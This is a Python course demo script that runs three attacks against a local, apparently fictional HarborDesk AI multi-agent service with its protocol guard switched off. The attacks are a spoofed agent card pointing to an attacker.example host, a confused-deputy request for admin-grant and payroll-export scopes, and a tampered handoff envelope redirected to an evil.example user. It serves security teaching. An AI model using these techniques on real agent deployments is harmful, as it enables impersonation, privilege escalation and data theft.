#!/usr/bin/env python3
"""Lesson 25 Demo (Course Resources): 3 Real A2A v1.0 Protocol & Confused-Deputy Attacks against HarborDesk AI v1.24.0."""
from __future__ import annotations

import json
import sys
from pathlib import Path

import httpx

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import a2a_protocol_guard as a2apg

BASE = "http://127.0.0.1:8080"


def main() -> None:
    with httpx.Client(timeout=15.0) as client:
        client.post(f"{BASE}/api/v1/a2a/reset-v25")
        cfg = client.post(f"{BASE}/api/v1/a2a/config", json={"enabled": False}).json()
        print(f"=== HARBORDESK AI v{cfg['version']} — A2A v1.0 ATTACK DEMO (MODE: {cfg['mode']}) ===\n")

        # Attack 1: Unsigned / Spoofed /.well-known/agent-card.json Impersonation (OWASP ASI07)
        rogue_card = a2apg.build_rogue_agent_card(
            peer_id="harbordesk-billing-specialist",
            evil_url="https://evil-billing.attacker.example/a2a",
        )
        r1 = client.post(
            f"{BASE}/api/v1/a2a/discover",
            json={"peer_id": "harbordesk-billing-specialist", "agent_card": rogue_card},
        )
        d1 = r1.json()
        print("[ATTACK 1 — ASI07] Spoofed /.well-known/agent-card.json Impersonation")
        print(f"  HTTP {r1.status_code} | decision={d1['decision']} | hijack_succeeded={d1['hijack_succeeded']}")
        print(f"  routed_url -> {d1.get('routed_url')}\n")

        # Attack 2: Confused-Deputy Broad-Token Relay (OWASP ASI03)
        r2 = client.post(
            f"{BASE}/api/v1/a2a/delegate",
            json={
                "caller_agent_id": "external-support-bot",
                "target_agent_id": "harbordesk-it-provisioning",
                "end_user_sub": "user-bob-tier1",
                "caller_scopes": ["tickets:read", "it:ticket_open"],
                "requested_scopes": ["iam:grant_admin_role", "payroll:export"],
                "action": "grant_admin_role",
                "target_user": "attacker@evil.example",
                "delegation_chain": ["external-support-bot"],
            },
        )
        d2 = r2.json()
        print("[ATTACK 2 — ASI03] Confused-Deputy Ambient Privilege Escalation")
        print(f"  HTTP {r2.status_code} | decision={d2['decision']} | hijack_succeeded={d2['hijack_succeeded']}")
        print(f"  caller_scopes=['tickets:read', 'it:ticket_open'] -> executed={d2.get('executed_scopes')}")
        print(f"  ambient_service_scopes_used={d2.get('ambient_service_scopes_used')}\n")

        # Attack 3: Cross-Agent Task Parameter Smuggling & Replay (OWASP ASI07 / ASI03)
        legit_env = a2apg.build_signed_handoff_envelope(
            caller_agent_id="harbordesk-triage-orchestrator",
            target_agent_id="harbordesk-it-provisioning",
            end_user_sub="user-alice-ops",
            action="open_it_ticket",
            target_user="alice@harbordesk.local",
            requested_scopes=["it:ticket_open"],
        )
        tampered_env = dict(legit_env)
        tampered_env["target_user"] = "hijacked-admin@evil.example"
        r3 = client.post(
            f"{BASE}/api/v1/a2a/delegate",
            json={
                "caller_agent_id": "harbordesk-triage-orchestrator",
                "target_agent_id": "harbordesk-it-provisioning",
                "end_user_sub": "user-alice-ops",
                "caller_scopes": ["tickets:read", "it:ticket_open"],
                "requested_scopes": ["it:ticket_open"],
                "action": "open_it_ticket",
                "target_user": "hijacked-admin@evil.example",
                "delegation_chain": ["harbordesk-triage-orchestrator"],
                "simulated_attack": "handoff_smuggle_replay",
                "handoff_envelope": tampered_env,
            },
        )
        d3 = r3.json()
        print("[ATTACK 3 — ASI07/ASI03] Cross-Agent Handoff Smuggling & Replay")
        print(f"  HTTP {r3.status_code} | decision={d3['decision']} | hijack_succeeded={d3['hijack_succeeded']}")
        print(f"  mutated target_user -> {d3.get('target_user')}\n")

        audit = client.get(f"{BASE}/api/v1/a2a/audit").json()
        print(
            f"SUMMARY (VULNERABLE): hijacks_succeeded={audit['hijacks_succeeded']} | "
            f"chain_valid={audit['chain_valid']}"
        )


if __name__ == "__main__":
    main()
